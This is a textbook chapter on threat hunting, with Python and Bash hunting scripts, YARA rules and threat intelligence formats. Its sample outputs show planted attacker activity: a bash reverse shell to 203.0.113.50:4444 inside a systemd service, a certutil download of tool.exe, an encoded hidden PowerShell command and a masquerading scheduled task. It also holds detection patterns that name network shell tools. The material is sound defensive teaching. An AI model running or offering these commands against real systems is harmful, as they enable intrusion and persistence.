# Chapter 8. Threat Hunting and Threat Intelligence


Detection rules catch what you already know to look for. **Threat hunting** is the proactive search for attackers who have slipped past them. A hunter starts from a hypothesis ("an attacker could be persisting through scheduled tasks we do not alert on"), searches the data, and either finds something or comes away with better knowledge of normal and often a new detection rule. This chapter covers how to plan hunts, the core analysis techniques, three worked hunts and how threat intelligence feeds the whole process.

## 8.1 What hunting is and is not

Hunting is not staring at dashboards or re-running the same searches every day; that is monitoring. It is not triaging alerts either. A hunt is a time-boxed investigation driven by a question that existing detections do not answer. Every hunt should end with one of three outcomes:

- **Found something**: escalate to incident response (Chapter 12).
- **Found nothing, learned something**: document what normal looks like and which data was missing.
- **Built something**: a new detection, a dashboard, a hardening recommendation or a data collection fix.

The third outcome is where most of the long-term value lies. A mature program measures hunting by the detections and improvements it produces, not by the number of hunts run.

## 8.2 Kinds of hypothesis

| Type | Starting point | Example |
| --- | --- | --- |
| Intelligence-driven | A report about a threat group or campaign | "Group X uses `certutil` to download tools. Has that happened here?" |
| TTP-driven | An ATT&CK technique you have weak coverage for | "Attackers may persist through new scheduled tasks named like legitimate software." |
| Anomaly or baseline | Statistical outliers in your own data | "Which processes run on only one or two of our 3,000 workstations?" |
| Situational | A change in your environment or risk | "We just acquired a company. Are any of its hosts beaconing out?" |

Good hypotheses are specific and testable with data you have. "Look for hackers" is not a hypothesis; "find PowerShell started by Office applications in the last 30 days" is.

## 8.3 A hunting process

Several frameworks describe hunting. **PEAK** (Prepare, Execute, Act with Knowledge), published by Splunk's SURGe team in 2023, is a clear modern one, and the older **TaHiTI** model from Dutch financial institutions is similar. In practice:

1. **Prepare.** Choose the topic, write the hypothesis, map it to ATT&CK, identify the data sources and check they exist and are complete for the period. Set a time box (often one to five days).
2. **Execute.** Search, stack, filter and pivot. Start broad, then narrow. Keep notes as you go: queries, what you excluded and why, and what you found.
3. **Act.** Escalate findings. Write up the hunt. Turn repeatable logic into detections, and fix any data gaps you found.

Store hunt write-ups somewhere searchable, so the next hunter on a similar topic starts from your notes rather than from zero.

## 8.4 Core techniques

- **Searching** for specific known patterns: a command line, a file name, a domain.
- **Stacking** (also called frequency analysis or long-tail analysis): count how often each value occurs across many systems and examine the rarest. On 3,000 workstations, a program that runs on 2,995 of them is almost certainly fine; one that runs on 2 deserves a look.
- **Grouping and clustering**: put events together by shared features (same parent process, same hash, same destination, same hour) to see campaigns rather than single events.
- **Baselining and outliers**: compare an entity with its own history or its peers. A finance clerk downloading ten times their normal volume, or a server talking to a country it never has before.
- **Visualising**: timelines, process trees and graphs of logins between machines make patterns obvious that tables hide.

## 8.5 Worked example: stacking process creation

**Hypothesis:** malware or attacker tools on our workstations will appear as rare parent and child process combinations, or as programs running from user-writable folders.

**Data:** a week of process-creation events (Sysmon event 1 or EDR process events) from 60 workstations, exported with host, user, parent image, image and command line. This sample set was generated for the book and contains normal activity plus a few planted findings.

```python
#!/usr/bin/env python3
"""stack_processes.py: 'stack' process-creation events to find the rare and the odd.

Stacking means counting how often each value occurs across many hosts. Attacker
activity is usually rare, so the bottom of the stack is where to look first.
Input: JSON lines with host, user, parent, image and command_line fields
(for example exported from Sysmon event 1 or EDR process events).
"""
import json
import re
import sys
from collections import defaultdict

USER_WRITABLE = re.compile(r"\\(Users\\Public|AppData\\Local\\Temp|Downloads|ProgramData)\\", re.I)
LOLBINS = {"certutil.exe", "mshta.exe", "regsvr32.exe", "rundll32.exe", "bitsadmin.exe",
           "wmic.exe", "schtasks.exe", "msbuild.exe", "installutil.exe"}


def basename(path):
    return path.rsplit("\\", 1)[-1].lower()


def main(path, max_hosts=2):
    pairs = defaultdict(set)              # (parent exe, child exe) -> hosts where seen
    examples = {}
    with open(path) as f:
        events = [json.loads(line) for line in f]
    for e in events:
        key = (basename(e["parent"]), basename(e["image"]))
        pairs[key].add(e["host"])
        examples.setdefault(key, e)

    total_hosts = len({e["host"] for e in events})
    print(f"{len(events)} events from {total_hosts} hosts, {len(pairs)} distinct parent->child pairs\n")
    print(f"Rare parent->child pairs (seen on <= {max_hosts} hosts):")
    for key, hosts in sorted(pairs.items(), key=lambda kv: len(kv[1])):
        if len(hosts) > max_hosts:
            break
        ex = examples[key]
        print(f"  {len(hosts)} host(s)  {key[0]} -> {key[1]:<16} {sorted(hosts)}  {ex['command_line'][:70]}")

    print("\nExecutables started from user-writable folders:")
    for e in events:
        if USER_WRITABLE.search(e["image"]):
            print(f"  {e['host']}  {e['image']}")

    print("\nLiving-off-the-land binaries (review each):")
    for e in events:
        if basename(e["image"]) in LOLBINS:
            print(f"  {e['host']}  {e['command_line'][:90]}")


if __name__ == "__main__":
    main(sys.argv[1])
```

```text
$ python3 stack_processes.py process_events.jsonl
3295 events from 60 hosts, 14 distinct parent->child pairs

Rare parent->child pairs (seen on <= 2 hosts):
  1 host(s)  powershell.exe -> svchost.exe      ['WS017']  C:\Users\Public\svchost.exe
  1 host(s)  explorer.exe -> setuphelper.exe  ['WS033']  SetupHelper.exe
  1 host(s)  svchost.exe -> schtasks.exe     ['WS017']  schtasks /create /tn "OneDrive Update" /tr C:\Users\Public\svchost.exe
  1 host(s)  winword.exe -> powershell.exe   ['WS017']  powershell -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQ
  1 host(s)  cmd.exe -> certutil.exe     ['WS042']  certutil -urlcache -split -f http://203.0.113.50/tool.exe C:\Users\use

Executables started from user-writable folders:
  WS017  C:\Users\Public\svchost.exe
  WS033  C:\Users\user033\Downloads\SetupHelper.exe

Living-off-the-land binaries (review each):
  WS017  schtasks /create /tn "OneDrive Update" /tr C:\Users\Public\svchost.exe /sc minute /mo 30
  WS042  certutil -urlcache -split -f http://203.0.113.50/tool.exe C:\Users\user042\AppData\Local\T
```

Out of 3,295 events, the stack reduces the review to a handful of lines. Working through them:

- **WS017 is compromised.** Word started an encoded PowerShell command (a malicious macro), PowerShell started a program called `svchost.exe` from `C:\Users\Public` (the real `svchost.exe` lives only in `System32`), and that program created a scheduled task named "OneDrive Update" that runs it every 30 minutes. That is initial access, execution, masquerading and persistence in three events. Escalate to incident response.
- **WS042** used `certutil`, a Windows certificate tool, to download an executable from the same IP address seen in Chapter 7's network alerts. Attackers abuse `certutil` this way often enough that it has its own ATT&CK entry. Escalate.
- **WS033** ran `SetupHelper.exe` from the Downloads folder. This may be a user installing software. Check the file's hash and signature, ask the user, and check whether software installs are allowed.

Notice one subtlety. The pair `svchost.exe -> schtasks.exe` looks harmless by name, because the script compared only file names. The parent was really the fake `svchost.exe` in `C:\Users\Public`. Stack on full paths as well as names, and treat any system binary name running from the wrong folder as suspicious (ATT&CK calls this *Masquerading*, T1036).

**Act:** the WS017 sequence becomes three detections: Office spawning PowerShell (already written in Chapter 6), system binary names outside system folders, and scheduled tasks created by programs in user-writable paths.

## 8.6 Worked example: hunting for Linux persistence

**Hypothesis:** an attacker who compromised a Linux server will have set up a way back in: a cron job, a systemd service, an SSH key or a preload library.

The script below lists the usual persistence locations and highlights recent changes and suspicious content. It is read-only:

```bash
#!/usr/bin/env bash
# linux_persistence_hunt.sh: list common Linux persistence locations for review.
# Read-only. Run as root. Review everything modified recently or pointing at odd paths.
DAYS=${1:-30}

section() { printf '\n== %s\n' "$1"; }

section "Cron entries (system and users)"
grep -HvE '^\s*(#|$)' /etc/crontab /etc/cron.d/* /var/spool/cron/crontabs/* 2>/dev/null

section "Files in cron and systemd directories changed in the last $DAYS days"
find /etc/cron* /etc/systemd/system /usr/lib/systemd/system /lib/systemd/system \
     -type f -mtime -"$DAYS" -printf '%TY-%Tm-%Td %TH:%TM  %p\n' 2>/dev/null | sort

section "systemd services that run shells, network tools or files from temp folders"
grep -lE 'ExecStart=.*(/tmp/|/dev/shm/|/var/tmp/|bash -i|/dev/tcp|[ /]nc |curl |wget )' \
     /etc/systemd/system/*.service /usr/lib/systemd/system/*.service 2>/dev/null |
     while read -r f; do echo "$f: $(grep -m1 '^ExecStart=' "$f")"; done

section "SSH authorized_keys files"
for f in /root/.ssh/authorized_keys /home/*/.ssh/authorized_keys; do
    [ -f "$f" ] && { echo "$f ($(wc -l < "$f") keys, modified $(date -r "$f" '+%F %T'))";
                     awk '{print "   ", $1, $NF}' "$f"; }
done

section "Dynamic linker preloads (should normally be empty)"
[ -s /etc/ld.so.preload ] && cat /etc/ld.so.preload || echo "(none)"
env | grep -E '^LD_PRELOAD=' || true

section "Executable files in temp folders"
find /tmp /var/tmp /dev/shm -type f -perm -u+x -printf '%TY-%Tm-%Td %TH:%TM  %p\n' 2>/dev/null

section "Shell start-up files changed in the last $DAYS days"
find /etc/profile /etc/profile.d /etc/bash.bashrc /root/.bashrc /home/*/.bashrc /home/*/.profile \
     -type f -mtime -"$DAYS" 2>/dev/null
```

To test it, we planted three common persistence mechanisms on the test machine (a cron job running a hidden script from `/tmp`, a systemd service with a reverse shell, and an extra root SSH key) and ran the hunt for changes in the last day. The output is below. Two entries that belonged to the test environment's own tooling are marked as removed, and the normal system cron jobs are left out:

```text

== Cron entries (system and users)
/etc/cron.d/apt-update-check:*/15 * * * * root /tmp/.x/upd.sh >/dev/null 2>&1

== Files in cron and systemd directories changed in the last 1 days
2026-12-23 02:37  /etc/cron.d/apt-update-check
2026-12-23 02:37  /etc/systemd/system/dbus-helper.service

== systemd services that run shells, network tools or files from temp folders
/etc/systemd/system/dbus-helper.service: ExecStart=/bin/bash -c "bash -i >& /dev/tcp/203.0.113.50/4444 0>&1"

== SSH authorized_keys files
/root/.ssh/authorized_keys (1 keys, modified 2026-12-23 02:37:50)
    ssh-ed25519 backup@unknown

== Dynamic linker preloads (should normally be empty)
[one entry belonging to the test environment removed]

== Executable files in temp folders
2026-12-23 02:37  /tmp/.x/upd.sh

== Shell start-up files changed in the last 1 days
[one entry belonging to the test environment removed]
```

Every planted item stands out: the cron file named to look like an apt job but running `/tmp/.x/upd.sh` (a hidden folder in a temp directory), a "D-Bus helper" service that opens an interactive shell to an external address, and a root SSH key with an unfamiliar comment, all modified within minutes of each other. The legitimate cron entries for `e2scrub` and PHP session cleanup also appeared in the first section (omitted above); in a real hunt you would compare against a known-good baseline of the same server build.

The first version of this script also flagged `chrony-wait.service`, because the pattern `nc ` matched the end of the word `waitsync `. Tightening the pattern to `[ /]nc ` removed that false positive. Testing your hunting tools against both good and bad examples matters as much as testing detection rules.

## 8.7 YARA: hunting by content

**YARA** describes files by their content: strings, byte patterns and conditions. It is the standard way to share and hunt for malware, web shells and attacker tools. A rule has `meta` (description), `strings` (text, hex or regular expressions) and a `condition` that combines them.

These two rules hunt for PHP web shells that evaluate encoded data from HTTP requests, and for PowerShell "download cradles" that fetch and run code from the web:

```text
rule PHP_Webshell_Eval_Request
{
    meta:
        description = "PHP file that evaluates decoded data taken from an HTTP request"
        author = "Defensive Security and Incident Response (book example)"
        date = "2026-12-23"
        reference = "https://attack.mitre.org/techniques/T1505/003/"
    strings:
        $php = "<?php" nocase
        $exec1 = /\beval\s*\(/ nocase
        $exec2 = /\bassert\s*\(/ nocase
        $exec3 = /"as"\s*\.\s*"sert"/ nocase          // string-splitting trick
        $dec1 = "base64_decode" nocase
        $dec2 = "gzinflate" nocase
        $dec3 = "str_rot13" nocase
        $in1 = "$_POST" nocase
        $in2 = "$_REQUEST" nocase
        $in3 = "$_COOKIE" nocase
    condition:
        $php at 0 and filesize < 200KB and
        1 of ($exec*) and 1 of ($dec*) and 1 of ($in*)
}

rule PowerShell_Download_Cradle
{
    meta:
        description = "PowerShell that downloads a string from the web and executes it"
        author = "Defensive Security and Incident Response (book example)"
        date = "2026-12-23"
        reference = "https://attack.mitre.org/techniques/T1059/001/"
    strings:
        $dl1 = "DownloadString" nocase
        $dl2 = "DownloadData" nocase
        $dl3 = "Invoke-WebRequest" nocase
        $dl4 = "Net.WebClient" nocase
        $ex1 = "IEX" nocase fullword
        $ex2 = "Invoke-Expression" nocase
    condition:
        filesize < 500KB and 1 of ($dl*) and 1 of ($ex*)
}
```

Notice the defensive choices. The web shell rule requires three separate signals (an execution function, a decoding function and request input) rather than one, which keeps false positives low. It also includes the string-splitting trick `"as"."sert"` that attackers use to hide `assert` from simple searches. Conditions like `filesize < 200KB` and `$php at 0` make the rule fast and precise.

A small scanner applies the rules to a directory tree and records a hash for each match, so you can search for the same file elsewhere:

```python
#!/usr/bin/env python3
"""yara_scan.py: scan a directory tree with YARA rules and print matches with SHA-256.

Usage: python3 yara_scan.py hunting.yar /var/www
"""
import hashlib
import os
import sys

import yara


def sha256(path):
    h = hashlib.sha256()
    with open(path, "rb") as f:
        for block in iter(lambda: f.read(65536), b""):
            h.update(block)
    return h.hexdigest()


def main(rule_file, root):
    rules = yara.compile(filepath=rule_file)
    scanned = hits = 0
    for dirpath, _dirs, files in os.walk(root):
        for name in files:
            path = os.path.join(dirpath, name)
            scanned += 1
            try:
                matches = rules.match(path, timeout=30)
            except yara.Error as err:
                print(f"ERROR {path}: {err}")
                continue
            for m in matches:
                hits += 1
                print(f"MATCH {m.rule:<28} {path}  sha256={sha256(path)[:16]}...")
    print(f"\n{scanned} files scanned, {hits} match(es)")


if __name__ == "__main__":
    main(sys.argv[1], sys.argv[2])
```

We scanned a sample web root and scripts folder containing two malicious PHP files, one normal PHP file, one malicious PowerShell script and one normal backup script:

```text
$ python3 yara_scan.py hunting.yar samples
MATCH PowerShell_Download_Cradle   samples/scripts/update.ps1  sha256=c1741a5cb489bd93...
MATCH PHP_Webshell_Eval_Request    samples/www/cache.php  sha256=e5ecfb6a74e2c9ce...
MATCH PHP_Webshell_Eval_Request    samples/www/img.php  sha256=caa07789465b5f7a...

5 files scanned, 3 match(es)
```

Both web shells were found, including `img.php`, which hides `assert` and layers three encodings, and the normal `index.php` and `backup.ps1` were not flagged. Community rule collections (for example the YARA rules published by security vendors and researchers, and the YARA-Forge packages) give you thousands more; test any community rule on a sample of your own clean files before using it at scale, because a rule that flags half your web root wastes a day.

## 8.8 Threat intelligence

**Threat intelligence** is information about threats that helps you make decisions. It comes at three levels:

| Level | Audience | Example | Use |
| --- | --- | --- | --- |
| Strategic | Leaders | "Ransomware groups are targeting manufacturers in our region through VPN vulnerabilities" | Budget and priorities |
| Operational | Security managers, hunters | "Group X gets in through phishing with ISO attachments, then uses AnyDesk for persistence" | Hunts, detection priorities |
| Tactical | Analysts, tools | IP addresses, domains, file hashes, YARA and Sigma rules | Blocking, matching, enrichment |

Sources include government agencies (national CERTs and cyber centres publish advisories with indicators and detection guidance), industry sharing groups (ISACs), vendors, open-source feeds and your own incidents, which are the most relevant intelligence you will ever have.

Intelligence is shared in standard formats: **STIX** describes threats (indicators, malware, campaigns, relationships) in JSON, and **TAXII** is the protocol for exchanging STIX. **MISP** is a widely used open-source platform for storing and sharing intelligence, and **OpenCTI** is another. Feed tactical indicators into your SIEM and firewalls automatically, with an expiry date, because IP addresses and domains change hands and old indicators cause false positives.

Use intelligence actively: read each relevant advisory, ask whether the described techniques would work in your environment and whether you would see them, and turn the answers into hunts, detections and hardening tasks. That loop, from intelligence to hunt to detection, is the heart of a threat-informed defense.

## Key points

- Hunting is a time-boxed, hypothesis-driven search for what detections miss; measure it by the detections and fixes it produces.
- Write specific, testable hypotheses from intelligence, ATT&CK gaps, anomalies or changes in your environment.
- Stacking, grouping, baselining and visualising are the core techniques. Attackers are usually rare.
- Stack on full paths, not just names, to catch masquerading.
- Test hunting tools and YARA rules against known-good files as well as known-bad ones.
- Use strategic, operational and tactical intelligence for different decisions, and expire tactical indicators.

## Exercises

1. **(E)** Rewrite "look for malware" as two specific, testable hunting hypotheses.
2. **(E)** Why might a program that runs on 2 of 3,000 workstations deserve more attention than one that runs on 2,995?
3. **(M)** Modify `stack_processes.py` to stack on the full image path as well as the file name, and to flag any file named like a Windows system binary (`svchost.exe`, `lsass.exe`, `csrss.exe`, `services.exe`) running outside `C:\Windows\System32`. Show that it now flags the fake `svchost.exe` directly.
4. **(M)** Add a check to `linux_persistence_hunt.sh` for new or changed files in `/etc/sudoers.d/` and for user accounts with UID 0 other than root.
5. **(M)** Write a YARA rule that detects a JSP web shell which takes a command from a request parameter and passes it to `Runtime.getRuntime().exec`. Create one positive and one negative sample and test it.
6. **(H)** Pick a recent government advisory about a threat group. Extract three of its techniques, write a hunting hypothesis for each, list the data you would need, and say whether your environment (or lab) currently has that data.
